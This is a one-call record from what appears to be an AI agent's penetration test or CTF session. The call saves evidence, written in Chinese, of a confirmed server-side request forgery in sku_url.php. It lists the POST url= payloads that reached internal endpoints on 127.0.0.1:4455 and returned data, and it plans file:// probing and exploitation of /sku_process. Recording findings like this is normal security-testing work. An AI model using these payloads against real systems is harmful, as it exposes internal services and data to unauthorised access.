# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"SSRF 确认：http://127.0.0.1:8081/sku_url.php POST url= 参数由 file_get_contents 抓取并回显（/var/www/html/sku_url.php:34）。POST url=http://127.0.0.1:4455/sku_transfer 返回 {\"status\":\"success\",\"data\":[TRF123/TRF456/TRF789]}，/sku_validation 返回 VAL123/456/789 valid:true；内部 API 主机名 skumodel:4455。控制含义：可读取内网 HTTP 内容，可进一步 file:// 探测与 /sku_process 利用。","evidence_id":"sku_url_ssrf_confirmed","identifier":"save_ssrf_evidence"}
```

